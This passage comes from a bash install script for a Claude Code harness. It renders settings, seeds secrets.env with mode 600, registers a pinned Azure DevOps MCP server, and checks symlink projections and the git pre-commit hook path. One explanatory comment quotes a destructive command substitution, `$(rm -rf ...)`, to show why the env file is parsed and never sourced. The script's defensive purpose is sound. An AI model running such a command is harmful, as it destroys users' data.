  # AB#534: the same "$HOME/..."-spelled-in-source, absolutized-at-render
  # convention applies to sandbox.filesystem.allowWrite — the OS sandbox
  # cannot shell-expand "$HOME", so the literal string in
  # home/settings.base.json (e.g. "$HOME/.claude/gate-log.jsonl", the path
  # hooks write the gate log to, outside ${PROJECT_DIR}/${TMPDIR}) must
  # become a real absolute path in the rendered settings.json or the write
  # allowlist silently fails to match and the hook's write is blocked.
  local machine_src
  machine_src="$(machine_source)"
  jq -S -n --arg note "$GENERATED_NOTE" \
    --arg home "$HOME" \
    --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    --slurpfile base "$SRC_DIR/$SETTINGS_BASE_REL" \
    --slurpfile machine "$machine_src" \
    '
     def abshome: if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end;
     (($base[0] * ($machine[0]
       | with_entries(select(.key | IN($allow[]))
                      | select(.value | type == "string")
                      | select(.value | (startswith("/") or startswith("~")) | not)))) + {_generated: $note})
     | (.hooks[]?[]?.hooks[]?.command) |= abshome
     | (.sandbox.filesystem.allowRead[]?) |= abshome
     | (.sandbox.filesystem.allowWrite[]?) |= abshome
    '
}

# Warn loudly about anything the overlay tried to set that we dropped.
warn_rejected_machine_keys() {
  local machine_src key entry vtype
  machine_src="$(machine_source)"
  while IFS= read -r key; do
    [ -n "$key" ] || continue
    # A key naming a harness source is not merely dropped: it asks for a
    # workspace to be put into effect, which is refused (REQ-1045). Reported by
    # the apply pass, not a rollout's preflight — it is about this machine's
    # file, not the release.
    if printf '%s' "$key" | LC_ALL=C tr '[:upper:]' '[:lower:]' | grep -Eq "$SOURCE_SETTING_RE"; then
      [ "$PREFLIGHT" -eq 1 ] || bad "$machine_src sets '$key' — no setting can substitute a workspace for the release; it is rejected (not merged). Remove it."
      continue
    fi
    warn "ignoring '$key' in $machine_src — the machine overlay may only set: model, effortLevel, tui (shared policy lives in home/settings.base.json)"
  done < <(rejected_machine_keys "$machine_src")

  while IFS= read -r entry; do
    [ -n "$entry" ] || continue
    key="${entry%%|*}"
    vtype="${entry##*|}"
    if [ "$vtype" = path ]; then
      warn "ignoring '$key' in $machine_src — its value names a path, and the machine overlay may only set plain names (a path is how a setting would name a workspace as the source of the harness)"
      continue
    fi
    warn "ignoring '$key' in $machine_src — its value is a $vtype, and the machine overlay may only set plain string values (a structured value could carry a command)"
  done < <(rejected_machine_values "$machine_src")
}

generate_settings() {
  say "== Settings =="
  seed_machine_settings
  warn_rejected_machine_keys

  local out="$CLAUDE_DIR/settings.json"
  local rendered
  # A release whose settings source does not render is reported, not left to
  # `set -e`: a rollout's preflight runs in a context where errexit is off, and
  # must turn this into the refusal that keeps the old release in effect.
  if ! rendered="$(render_settings 2>/dev/null)" || [ -z "$rendered" ]; then
    bad "the release's $SETTINGS_BASE_REL (or the machine overlay $(machine_source)) does not render into settings — is it valid JSON?"
    say ""
    return 0
  fi

  # Post virtual migration the runtime dir is empty by definition — don't
  # inspect $out, it would resolve through the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "write $out (merge of home/settings.base.json + settings.machine.json)"
    say ""
    return 0
  fi

  if [ -L "$out" ]; then
    act "remove symlinked $out (generated settings must be a real file)"
    do_apply && rm "$out"
  fi

  if [ -f "$out" ]; then
    if [ "$(cat "$out")" = "$rendered" ]; then
      ok "$out is up to date"
      say ""
      return 0
    fi
    if ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
      local backup
      backup="$out.pre-install.$(date +%Y%m%d%H%M%S)"
      warn "$out was not generated by install.sh and differs — backing it up to $backup"
      act "backup $out → $backup (mode 600)"
      # The backup may carry whatever the user had in settings.json; keep it as
      # private as the original rather than inheriting the umask.
      if do_apply; then
        cp "$out" "$backup"
        chmod 600 "$backup"
      fi
    fi
  fi

  act "write $out (merge of home/settings.base.json + settings.machine.json)"
  do_apply && printf '%s\n' "$rendered" >"$out"
  say ""
}

# ── Step D: secrets + MCP registration ────────────────────────────────────────
seed_secrets() {
  say "== Secrets =="
  local secrets="$CLAUDE_DIR/secrets.env"
  if runtime_path_present "secrets.env"; then
    ok "$secrets exists (not overwritten)"
    # Content is never touched, but the mode is a security property --check
    # asserts, so repair it here rather than reporting an unfixable failure.
    if [ -f "$secrets" ] && [ "$(perms "$secrets")" != "600" ]; then
      act "chmod 600 $secrets"
      do_apply && chmod 600 "$secrets"
    fi
  else
    act "seed $secrets from secrets.env.example (chmod 600)"
    if do_apply; then
      cp "$SRC_DIR/secrets.env.example" "$secrets"
      chmod 600 "$secrets"
    fi
  fi
  say ""
}

# Version pin for the azure-devops MCP server. `npx -y <pkg>` without a version
# resolves to whatever latest is at the time of every launch, which silently
# turns a config file into a live remote-code dependency.
# The pin must name a version that actually exists: an unresolvable pin is not
# "safely pinned", it is a broken server (npx E404) AND a reserved supply-chain
# slot someone else could later publish into. Verify with
# `npm view "$AZDO_MCP_PKG" version` when bumping.
AZDO_MCP_PKG='@tiberriver256/mcp-server-azure-devops@0.1.47'

# Read one KEY from a dotenv-style file WITHOUT sourcing it. `. secrets.env`
# executes the file, so a config file the user (or anything with write access to
# it) edits becomes an arbitrary-code-execution sink — `FOO=$(rm -rf ...)` runs.
# Parse instead: last assignment wins, comments and blank lines ignored,
# surrounding single/double quotes stripped, no expansion of any kind.
#
# Handles, because real secrets.env files have all of these: CRLF line endings,
# indented lines, `export KEY=…`, blank/comment lines, quoted values, and an
# unquoted trailing comment (`PAT=abc # note` → `abc`). Last assignment wins.
read_env_value() {
  local file="$1" key="$2" line value=''
  while IFS= read -r line || [ -n "$line" ]; do
    # CRLF files would otherwise leave \r glued to every value
    line="${line%$'\r'}"
    # trim leading whitespace
    while :; do
      case "$line" in
        ' '*|$'\t'*) line="${line#?}" ;;
        *) break ;;
      esac
    done
    case "$line" in
      ''|'#'*) continue ;;
    esac
    line="${line#export }"
    [ "${line%%=*}" = "$key" ] || continue
    value="${line#*=}"
    case "$value" in
      # Quoted: take what's inside the quotes and ignore anything after them.
      \"*) value="${value#\"}"; value="${value%%\"*}" ;;
      \'*) value="${value#\'}"; value="${value%%\'*}" ;;
      *)
        # Unquoted: whitespace followed by '#' starts a trailing comment. A '#'
        # NOT preceded by whitespace is part of the value (tokens contain them).
        case "$value" in
          *[[:space:]]#*) value="${value%%[[:space:]]#*}" ;;
        esac
        while :; do
          case "$value" in
            *' '|*$'\t') value="${value%?}" ;;
            *) break ;;
          esac
        done
        ;;
    esac
  done <"$file"
  printf '%s' "$value"
}

register_mcp() {
  [ "$DO_MCP" -eq 1 ] || { say "== MCP == (skipped: --no-mcp)"; say ""; return 0; }
  say "== MCP =="
  if ! command -v claude >/dev/null 2>&1; then
    warn "claude CLI not on PATH — skipping MCP registration"
    say ""
    return 0
  fi

  # --dry-run must not read or act on secrets at all: announce and stop. This
  # keeps dry-run pure even without --no-mcp.
  if ! do_apply; then
    act "register azure-devops MCP (user scope, $AZDO_MCP_PKG) using the azure-cli session"
    say ""
    return 0
  fi

  local secrets="$CLAUDE_DIR/secrets.env"
  if [ ! -f "$secrets" ]; then
    warn "no $secrets — skipping MCP registration"
    say ""
    return 0
  fi

  local org project
  org="$(read_env_value "$secrets" AZURE_DEVOPS_ORG_URL)"
  project="$(read_env_value "$secrets" AZURE_DEVOPS_DEFAULT_PROJECT)"

  if [ -z "$org" ] || [ -z "$project" ]; then
    warn "AZURE_DEVOPS_ORG_URL/AZURE_DEVOPS_DEFAULT_PROJECT not set in secrets.env — skipping azure-devops MCP"
    say ""
    return 0
  fi

  # Prerequisite is now an authenticated az CLI session, not a stored PAT.
  # Warn (don't fail install) if none is present — the MCP server will simply
  # be unable to authenticate until the user runs `az login`.
  if command -v az >/dev/null 2>&1 && az account show >/dev/null 2>&1; then
    : # az CLI session present
  else
    warn "no active 'az login' session detected — azure-devops MCP will be registered but cannot authenticate until you run 'az login'"
  fi

  act "register azure-devops MCP (user scope, $AZDO_MCP_PKG)"
  # Idempotent: drop any prior user-scope registration, then add.
  claude mcp remove azure-devops --scope user >/dev/null 2>&1 || true

  # No secret is registered at all: AZURE_DEVOPS_AUTH_METHOD=azure-cli tells
  # the MCP server to authenticate using the locally logged-in `az` CLI
  # session (device-code/browser login once, cached token thereafter), the
  # same mechanism CI uses via OIDC federation (see .github/workflows/*.yml
  # and scripts/boards/azuredevops.sh's _resolve_auth). There is nothing here
  # to leak into argv or ~/.claude.json.
  local mcp_json
  mcp_json="$(jq -n --arg pkg "$AZDO_MCP_PKG" --arg org "$org" --arg project "$project" \
    '{command:"npx", args:["-y",$pkg], env:{
        AZURE_DEVOPS_ORG_URL:$org,
        AZURE_DEVOPS_DEFAULT_PROJECT:$project,
        AZURE_DEVOPS_AUTH_METHOD:"azure-cli"}}')"
  if claude mcp add-json azure-devops --scope user "$mcp_json" >/dev/null 2>&1; then
    ok "azure-devops MCP registered (azure-cli auth, no stored secret)"
    say "  NOTE: keep an active 'az login' session in the environment Claude Code"
    say "  launches in, or the server cannot authenticate. Run:"
    say "      az login"
    say "  Sessions persist across shells once logged in (cached under ~/.azure)."
  else
    bad "claude mcp add-json failed for azure-devops — register it by hand"
  fi
  say ""
}

# ── Step E: --check ───────────────────────────────────────────────────────────
# The MACHINE check: judged against the release in effect in the store, never
# against the clone it runs from, so it gives the same answer from every clone
# (one without the tag, on another branch, with uncommitted edits) and names
# the release. What describes the clone rather than the machine — runtime
# entries left in its tree, its core.hooksPath — is --check-workspace's.
CHECK_TAG=''
check_projection() {
  local rc=0 why have_release=0
  say "== Release in effect =="
  if [ -z "$STORE" ]; then
    : # store_resolve has already said why there is no store
  else
    release_pointer current || rc=$?
    case "$rc" in
      0)
        CHECK_TAG="$REL_TAG"
        if why="$(release_manifest_problem "$REL_DIR" "$REL_TAG")"; then
          have_release=1
          SRC_DIR="$REL_DIR"
          ok "release in effect: $REL_TAG (commit $(jq -r '.commit' "$REL_DIR/$RELEASE_MANIFEST"), $STORE/current)"
          release_check_declared "$REL_DIR" "$REL_TAG"
        else
          bad "the release in effect, $REL_TAG, $why — roll it out again"
        fi
        ;;
      1) bad "no release is in effect on this machine ($STORE/current is missing) — roll one out: bash scripts/install.sh --release <tag>" ;;
      *) bad "$REL_WHY — the store is not in a state any release is in effect from; resolve by hand, then roll a release out" ;;
    esac
  fi
  say ""
  say "== Check =="

  # The projected hooks parse their stdin with jq. Without it they cannot read a
  # tool call at all, so they allow everything — and their evidence log, also
  # built with jq, cannot record that they did. A harness whose gates are inert
  # is not an installed harness, so this is a failure, not a warning.
  if command -v jq >/dev/null 2>&1; then
    ok "jq is available — the governance hooks can run"
  else
    bad "jq is not on PATH — the projected hooks would be INERT (every gate allows, nothing is logged)"
  fi

  if [ -L "$CLAUDE_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink — roll out a release ('bash scripts/install.sh --release <tag>') to migrate it to a real directory"
  elif [ -d "$CLAUDE_DIR" ]; then
    ok "$CLAUDE_DIR is a real directory"
  else
    bad "$CLAUDE_DIR does not exist — roll out a release: bash scripts/install.sh --release <tag>"
  fi

  check_source_settings

  # Without a release in effect there is nothing to judge the projection
  # against; the failure above already says so.
  if [ "$have_release" -eq 0 ]; then
    # Still name every installed artifact that resolves into a workspace: that
    # is a finding with or without a release, and it is what a rollout migrates.
    local l t p w
    while IFS='|' read -r l t; do
      [ -n "$l" ] && [ -e "$CLAUDE_DIR/$l" ] || continue
      p="$(phys_of "$CLAUDE_DIR/$l")" && [ -n "$p" ] || continue
      w="$(workspace_root_of "$p")" || continue
      bad "$CLAUDE_DIR/$l resolves into a workspace ($w) — the harness in effect must come from the release store, never a git checkout; roll a release out to migrate it"
    done < <(projections)
    say "  (projection not judged: no release in effect)"
    check_report
    return
  fi

  local link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    check_link "$CLAUDE_DIR/$link" "$LINK_ROOT/$target"
  done < <(projections)

  check_skills_projection

  # A skill removed from home/skills/ leaves a dangling link behind, since
  # nothing prunes ~/.claude/skills. Advisory: a dangling link into home/skills
  # loads nothing; any OTHER entry, dangling or not, has already been judged
  # against the allowlist by check_skills_projection.
  local dangling
  for dangling in "$CLAUDE_DIR/$SKILLS_LINK_REL"/*; do
    [ -L "$dangling" ] || continue
    [ -e "$dangling" ] && continue
    warn "$CLAUDE_DIR/$SKILLS_LINK_REL/$(skills_show "${dangling##*/}") is a dangling symlink → $(skills_show "$(readlink "$dangling")") (its skill is gone from home/skills/; remove the link)"
  done

  check_forge_projection

  # settings.json: real file, parses, and matches what we would generate RIGHT
  # NOW. Content comparison, not mtime+marker: a hand-edit that keeps the
  # _generated key and touches the file passed the old freshness heuristic
  # while carrying arbitrary settings.
  local out="$CLAUDE_DIR/settings.json"
  if [ -L "$out" ]; then
    bad "$out is a symlink — it must be a generated real file"
  elif [ ! -f "$out" ]; then
    bad "$out is missing"
  elif ! jq empty "$out" >/dev/null 2>&1; then
    bad "$out is not valid JSON"
  elif ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
    bad "$out lacks the _generated marker — it was not produced by install.sh"
  else
    ok "$out is generated and parses"
    local rendered keys
    rendered="$(render_settings 2>/dev/null)" || rendered=''
    if [ -n "$rendered" ] && [ "$(cat "$out")" = "$rendered" ]; then
      ok "$out matches the settings of release $CHECK_TAG (home/settings.base.json + settings.machine.json)"
    else
      # Name the top-level keys that differ, so a hand-added setting is
      # visible by name rather than as "something changed".
      keys="$(jq -rn --slurpfile a "$out" --argjson b "${rendered:-null}" \
        '($a[0]) as $a | if ($b | type) == "object" then
           [(($a | keys) + ($b | keys)) | unique[] | select($a[.] != $b[.])] | join(", ")
         else "" end' 2>/dev/null)" || keys=''
      bad "$out differs from what install.sh would generate for release $CHECK_TAG${keys:+ (keys: $keys)} (hand-edited, or its inputs changed) — repair with 'bash scripts/install.sh'"
    fi
    check_rendered_policy "$out"
  fi

  # secrets.env must not be world/group readable.
  local secrets="$CLAUDE_DIR/secrets.env"
  if [ -f "$secrets" ]; then
    local mode
    mode="$(perms "$secrets")"
    if [ "$mode" = "600" ]; then
      ok "$secrets is mode 0600"
    else
      bad "$secrets is mode $mode, expected 600"
    fi
  fi

  check_report
}

# The machine check's verdict, naming the release it was judged against.
check_report() {
  say ""
  if [ "$fail" -ne 0 ]; then
    say "check FAILED (${#failures[@]} problem(s))${CHECK_TAG:+ — release in effect: $CHECK_TAG}:"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi
  say "check passed — release in effect: $CHECK_TAG."
  return 0
}

# ── --check-workspace ─────────────────────────────────────────────────────────
# What describes THIS CLONE, not the machine: runtime entries left inside its
# tree (REQ-475) and its core.hooksPath wiring (AB#523/AB#706). Kept out of
# --check so the machine's verdict is the same from every clone.
check_workspace() {
  say "== Workspace: $REPO_DIR (this clone — not the harness in effect) =="

  # Source-tree purity: no git-ignored runtime entries left in the repo tree.
  # Only '!!' (ignored) entries count — a plain-untracked '??' file is the
  # user's business, not runtime leakage, and must not fail the check.
  local -a stragglers=()
  local purity_rc=0
  collect_runtime_entries || purity_rc=$?
  if [ "$purity_rc" -ne 0 ]; then
    bad "could not inspect the repo tree for runtime entries — git status failed (exit $purity_rc): $RUNTIME_PROBE_ERR"
  else
    local rec path entry_status
    for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
      entry_status="${rec:0:2}"
      path="${rec:3}"
      path="${path%/}"
      [ -n "$path" ] || continue
      case "$path" in
        .DS_Store|*/.DS_Store) continue ;;
      esac
      [ "$entry_status" = '!!' ] && stragglers+=("$path")
    done
    if [ ${#stragglers[@]} -eq 0 ]; then
      ok "no runtime (git-ignored) entries inside the repo tree"
    else
      bad "runtime entries still inside the repo tree: ${stragglers[*]}"
    fi
  fi

  check_git_hooks

  say ""
  if [ "$fail" -ne 0 ]; then
    say "workspace check FAILED (${#failures[@]} problem(s)):"
    printf '  - %s\n' "${failures[@]}"
    return 1
  fi
  say "workspace check passed."
  return 0
}

# Defense in depth: even if the merge or the overlay allowlist were subverted,
# the file Claude Code actually loads must still carry the shared guardrails.
# Asserted against home/settings.base.json rather than a hardcoded list so it
# tracks the base automatically.
check_rendered_policy() {
  local out="$1" base="$SRC_DIR/$SETTINGS_BASE_REL"
  local missing

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.ask // []) - (.permissions.ask // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.ask entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.ask entry from the shared base"
  fi

  missing="$(jq -r --slurpfile b "$base" \
    '($b[0].permissions.deny // []) - (.permissions.deny // []) | .[]' "$out" 2>/dev/null || true)"
  if [ -n "$missing" ]; then
    bad "$out is missing permissions.deny entries from the shared base: $(tr '\n' ' ' <<<"$missing")"
  else
    ok "$out carries every permissions.deny entry from the shared base"
  fi

  # AB#535: render_settings absolutizes "$HOME/..."-spelled hook commands at
  # render time; the base source keeps the literal $HOME spelling on purpose
  # (see render_settings). Rewrite the base's commands the same way before
  # comparing, so this stays a "same hooks" check rather than a
  # "same spelling" check that would fail on every correctly-rendered file.
  # shellcheck disable=SC2016  # literal $HOME/ prefix inside a jq string, not a shell expansion
  if jq -e --slurpfile b "$base" --arg home "$HOME" \
    '.hooks.PreToolUse == ($b[0].hooks.PreToolUse
       | map(.hooks |= map(.command |=
           (if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end))))' \
    "$out" >/dev/null 2>&1; then
    ok "$out carries the shared hooks.PreToolUse block"
  else
    bad "$out does not carry the shared hooks.PreToolUse block from home/settings.base.json"
  fi
}

# AB#639 / REQ-635: the projected forge port must be present, current, and must
# contain NOTHING ELSE.
#
# "Nothing else" is not tidiness. port.sh enumerates its available platforms by
# globbing this very directory, so any extra .sh file dropped in here becomes a
# selectable FORGE_PLATFORM that the dispatcher will source — a stray file is an
# adapter. queue.sh is the named case (see the projection map's comment) and is
# reported specifically, because its presence here is the exact substitute path
# REQ-635 forbids rather than a generic stray.
check_forge_projection() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0 before

  forge_refuse_source_symlinks

  # Judged FIRST. A symlinked ~/.claude/forge would let every assertion below
  # resolve through the link and report a clean projection for a directory
  # port.sh is not even looking at (it resolves its own location with `cd -P`).
  forge_dir_usable "$dir" || return 0

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    check_link "$dir/$name" "$LINK_ROOT/$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $SRC_DIR/$FORGE_SRC_REL — an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # check_link has already reported every missing link; with no directory at
  # all there is nothing to scan for strays, and claiming it is clean would be
  # a green line on an uninstalled runtime.
  [ -d "$dir" ] || return 0

  # Counted, not a `fail` flag compare: `fail` is already 1 whenever anything
  # earlier in the run failed, so comparing it would print the clean line over
  # the top of this scan's own findings.
  before="${#failures[@]}"
  forge_report_strays "$dir"
  [ "${#failures[@]}" -eq "$before" ] && ok "$dir carries only the projected forge port (no $FORGE_NOT_PROJECTED, no stray adapter)"
  return 0
}

# AB#664: every first-party skill is projected, and nothing else sits in
# ~/.claude/skills unless the allowlist names it — this is what makes a
# hand-dropped skill fail every --check.
check_skills_projection() {
  local entry name dir="$CLAUDE_DIR/$SKILLS_LINK_REL" project=1 before findings exempted besides=''
  # Counted, not a flag compare (check_forge_projection's reasoning): the
  # clean line prints only when THIS function reported nothing — no FAIL (an
  # unreadable allowlist included) and no warning.
  before="${#failures[@]}" findings="$SKILLS_FINDINGS" exempted="$SKILLS_EXEMPTED"
  skills_allowlist_load
  # A symlinked runtime directory is reported, and what it points at is still
  # judged below: --check writes nothing.
  skills_dir_usable "$dir" || true
  skills_source_dir_usable || project=0
  for entry in "$SRC_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skills_source_admitted "$name" || continue
    [ "$project" -eq 1 ] && [ -d "$entry" ] || continue
    check_link "$dir/$name" "$LINK_ROOT/$SKILLS_SRC_REL/$name"
  done
  skills_report_unlisted "$dir"
  if [ "${#failures[@]}" -eq "$before" ] && [ "$SKILLS_FINDINGS" -eq "$findings" ] && [ -d "$dir" ]; then
    # The exempt folders were not judged (their note: lines say so); the clean
    # line must not claim they are skills.
    [ "$SKILLS_EXEMPTED" -eq "$exempted" ] || besides=" (besides Claude Code's own exempt folders, noted above)"
    ok "$dir holds only projected first-party skills and skills $SKILLS_ALLOWLIST_REL names$besides"
  fi
  return 0
}

check_link() {
  local link="$1" want="$2"
  if [ ! -L "$link" ]; then
    bad "$link is not a symlink"
    return
  fi
  local got phys ws
  got="$(readlink "$link")"
  # Judged on where the artifact RESOLVES, through every link: an installed
  # artifact inside a git checkout is a workspace in effect, whatever the link
  # text says (REQ-1045).
  if [ -e "$link" ] && phys="$(phys_of "$link")" && [ -n "$phys" ] \
     && ws="$(workspace_root_of "$phys")"; then
    bad "$link resolves into a workspace ($ws) — the harness in effect must come from the release store, never a git checkout; repair with 'bash scripts/install.sh'"
    return
  fi
  if [ "$got" != "$want" ]; then
    bad "$link → $got (expected $want)"
    return
  fi
  if [ ! -e "$link" ]; then
    bad "$link → $want, which does not exist"
    return
  fi
  ok "$link → $want"
}

# stat(1) is not portable between BSD (macOS) and GNU (CI) — normalise here.
# `stat -f` means "custom FORMAT" on BSD but "filesystem status" on GNU, where
# it takes no FORMAT argument at all: GNU stat then treats the format string
# as an extra FILE operand, fails to stat it, but still prints filesystem
# info for the real file to STDOUT before exiting non-zero. `2>/dev/null`
# only silences stderr, so that stray stdout used to survive into the `||`
# fallback's output and corrupt it (e.g. a real "600" mode became a
# multi-line blob with "600" appended at the end, never comparing equal to
# "600"). Only trust an attempt's stdout when that same attempt succeeded.
mtime() {
  [ -e "$1" ] || { echo 0; return; }
  local out
  out="$(stat -c %Y "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f %m "$1"
}
perms() {
  local out
  out="$(stat -c '%a' "$1" 2>/dev/null)" && { printf '%s\n' "$out"; return; }
  stat -f '%Lp' "$1"
}

# ── Step F: git hooks (secret-scan pre-commit, AB#523) ───────────────────────
# `core.hooksPath` is set LOCAL to this repo's own .git/config, never
# globally (`git config --global`): a global hooksPath would silently point
# EVERY repo on the machine at this repo's gitleaks rule and .gitleaks.toml,
# which is specific to dotfiles-claude's own secrets (AzDO/Figma PATs). Local
# scope also means this survives the source/runtime split cleanly: the hook
# script lives in the repo's own working tree (scripts/git-hooks/pre-commit,
# tracked by git, same as any other script here) and is wired through the
# repo's own git config — neither depends on $CLAUDE_DIR at all, so it works
# whether or not ~/.claude has been migrated off the legacy whole-repo symlink
# yet. That is the property AB#523 asked for: "the only control that helps a
# still-symlinked machine."
GIT_HOOKS_DIR="scripts/git-hooks"

# AB#706: does a commit in $REPO_DIR actually run OUR pre-commit? A string
# compare of core.hooksPath against "scripts/git-hooks" is wrong both ways.
# Too strict: Claude Code's worktree creation rewrites the shared .git/config's
# value to the ABSOLUTE path of that same directory, which --check FAILed and
# apply sent to "resolve by hand". Too lax, for any re-implementation of git's
# path rules in this script: git expands `~user/` and `%(prefix)/`, keeps a
# trailing newline that `$(git config --get)` strips, reads include.path,
# includeIf and config.worktree overrides that `git config --local --get` never
# sees, and roots a relative value at core.worktree — each of which once let
# --check say "ok" while git ran something else. So nothing here interprets
# the value: git is asked which hooks DIRECTORY it searches.
#
# Values that are COMPARED or used as paths (the configured value, git's
# hooks dir) travel in HOOKS_* globals filled by hooks_capture, not through a
# bare `$(…)`: a substitution strips trailing newlines, which is exactly the
# difference between "scripts/git-hooks" and the hook-less
# "scripts/git-hooks<newline>". Message fragments may use `$(…)` freely.

# Every git call in this section drops GIT_DIR / GIT_WORK_TREE /
# GIT_COMMON_DIR, so an exported repository selection (an install.sh run from
# inside a git hook, say) cannot point it at another repository. That is all it
# does: config injected through the environment (`git -c`,
# GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n, GIT_CONFIG_GLOBAL/
# SYSTEM) still reaches git — deliberately, since the environment may pass
# needed settings such as safe.directory that way. hooks_probe instead refuses
# a core.hooksPath that comes from there (HOOKS_RC 4).
hooks_git() {
  (
    unset GIT_DIR GIT_WORK_TREE GIT_COMMON_DIR
    git "$@"
  )
}

# Runs `hooks_git "$@"` and sets HOOKS_OUT to its stdout minus exactly ONE
# trailing newline (git's record terminator); the `x` sentinel keeps any
# newline that belongs to the value itself. Returns git's failure as 1 with
# HOOKS_OUT empty.
hooks_capture() {
  HOOKS_OUT="$(hooks_git "$@" 2>/dev/null && printf x)" || { HOOKS_OUT=""; return 1; }
  HOOKS_OUT="${HOOKS_OUT%x}"
  HOOKS_OUT="${HOOKS_OUT%$'\n'}"
}

# Which hooks directory does git search for $REPO_DIR, and is it ours?
# `rev-parse --git-path hooks` goes through git's own path machinery with the
# effective core.hooksPath applied; `--path-format=absolute` (git >= 2.31)
# makes it absolute. It is the DIRECTORY that is judged, never the resolved
# pre-commit file: `--git-path hooks/pre-commit` resolves a symlinked
# pre-commit to its target, so a foreign dir (or .git/hooks) holding a symlink
# or hardlink to our pre-commit beside its own real hooks would compare equal
# file-wise — and repointing it would silently drop those hooks. Directory
# identity (`-ef`, device+inode) is what git's lookup of EVERY hook depends on.
# Asked from the work tree with explicit --git-dir/--work-tree, the way
# `git commit` resolves a relative value: a plain `git -C "$REPO_DIR"
# rev-parse` resolves it against $REPO_DIR instead, which differs when
# core.worktree points elsewhere.
# The absolute answer alone is not the kernel's view: git's forgiving realpath
# collapses `..` after a missing component or a FILE, so
# "README.md/../scripts/git-hooks" reads as our dir while the hook lookup
# itself (a plain path under the work tree) finds nothing there. So the
# UNRESOLVED answer is also taken, joined onto the work tree exactly as git's
# lookup sees it, and that path — HOOKS_DIR — must be ours by `-ef` (a real
# stat) too. HOOKS_DIR is also what the real-hook check lists and what
# messages show: the place git actually looks.
# Sets HOOKS_DIR (empty if git could not answer) and returns 0 = git searches
# $REPO_DIR/$GIT_HOOKS_DIR; 1 = another directory; 2 = git could not answer;
# 3 = our pre-commit is missing, so nothing can be "ours". All but 0 are
# fail-closed "not ours". An older git does not fail on --path-format:
# rev-parse echoes unknown flags back with exit 0, so an absolute answer that
# is not an absolute path is rc 2 — never a fallback to comparing strings.
git_hooks_dir_is_ours() {
  local top gitdir abs ours="$REPO_DIR/$GIT_HOOKS_DIR"
  HOOKS_DIR=""
  hooks_capture -C "$REPO_DIR" rev-parse --show-toplevel || return 2
  top="$HOOKS_OUT"
  hooks_capture -C "$REPO_DIR" rev-parse --absolute-git-dir || return 2
  gitdir="$HOOKS_OUT"
  [ -n "$top" ] && [ -n "$gitdir" ] || return 2
  hooks_capture --git-dir="$gitdir" --work-tree="$top" -C "$top" \
    rev-parse --path-format=absolute --git-path hooks || return 2
  case "$HOOKS_OUT" in
    /*) abs="$HOOKS_OUT" ;;
    *) return 2 ;;
  esac
  hooks_capture --git-dir="$gitdir" --work-tree="$top" -C "$top" \
    rev-parse --git-path hooks || return 2
  case "$HOOKS_OUT" in
    '') return 2 ;;
    /*) HOOKS_DIR="$HOOKS_OUT" ;;
    *) HOOKS_DIR="$top/$HOOKS_OUT" ;;
  esac
  [ -e "$ours/pre-commit" ] || return 3
  [ "$abs" -ef "$ours" ] && [ "$HOOKS_DIR" -ef "$ours" ]
}

# A value quoted for a one-line message: '…' normally, bash's $'…' form when
# it carries a newline or other control character.
show_hookspath() {
  case "$1" in
    *[![:print:]]*) printf '%q' "$1" ;;
    *) printf "'%s'" "$1" ;;
  esac
}

# Where the effective core.hooksPath comes from (git's --show-origin, e.g.
# "file:.git/config.worktree"), for messages.
hookspath_origin() {
  local o
  o="$(hooks_git -C "$REPO_DIR" config --show-origin --get core.hooksPath 2>/dev/null | head -n 1 | cut -f1)" || true
  printf '%s' "${o:-an unknown origin}"
}

# The prologue shared by install_git_hooks and check_git_hooks. Sets:
#   HOOKS_GOT    .git/config's own [core] value — the one install.sh writes
#   HOOKS_EFF    the value git actually uses (includes, config.worktree, global)
#   HOOKS_NOTE   " (from <origin>…)" when those differ, else empty
#   HOOKS_SHOWN  the effective value for messages ("unset" when empty) + note
#   HOOKS_SCOPE  git's --show-scope for the effective value (local, worktree,
#                global, system, command; empty when unset)
#   HOOKS_DIR    the hooks directory git searches (see git_hooks_dir_is_ours)
#   HOOKS_RC     git_hooks_dir_is_ours's verdict, or 4 = the effective value
#                comes from the ENVIRONMENT of this run (scope "command": `git
#                -c`, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n; or
#                global/system redirected by GIT_CONFIG_GLOBAL/SYSTEM). That is
#                not what a plain commit in this repo will use, so it is neither
#                judged nor written over.
# HOOKS_GOT non-empty with a note means something ABOVE .git/config's [core]
# value wins (config.worktree, a later include): a write there changes nothing.
hooks_probe() {
  hooks_capture -C "$REPO_DIR" config --local --get core.hooksPath || true
  HOOKS_GOT="$HOOKS_OUT"
  hooks_capture -C "$REPO_DIR" config --get core.hooksPath || true
  HOOKS_EFF="$HOOKS_OUT"
  HOOKS_SCOPE=""
  hooks_capture -C "$REPO_DIR" config --show-scope --get core.hooksPath && HOOKS_SCOPE="${HOOKS_OUT%%$'\t'*}"
  HOOKS_NOTE=""
  if [ "$HOOKS_GOT" != "$HOOKS_EFF" ]; then
    HOOKS_NOTE=" (from $(hookspath_origin)"
    [ -z "$HOOKS_GOT" ] || HOOKS_NOTE="$HOOKS_NOTE, overriding .git/config's $(show_hookspath "$HOOKS_GOT")"
    HOOKS_NOTE="$HOOKS_NOTE)"
  fi
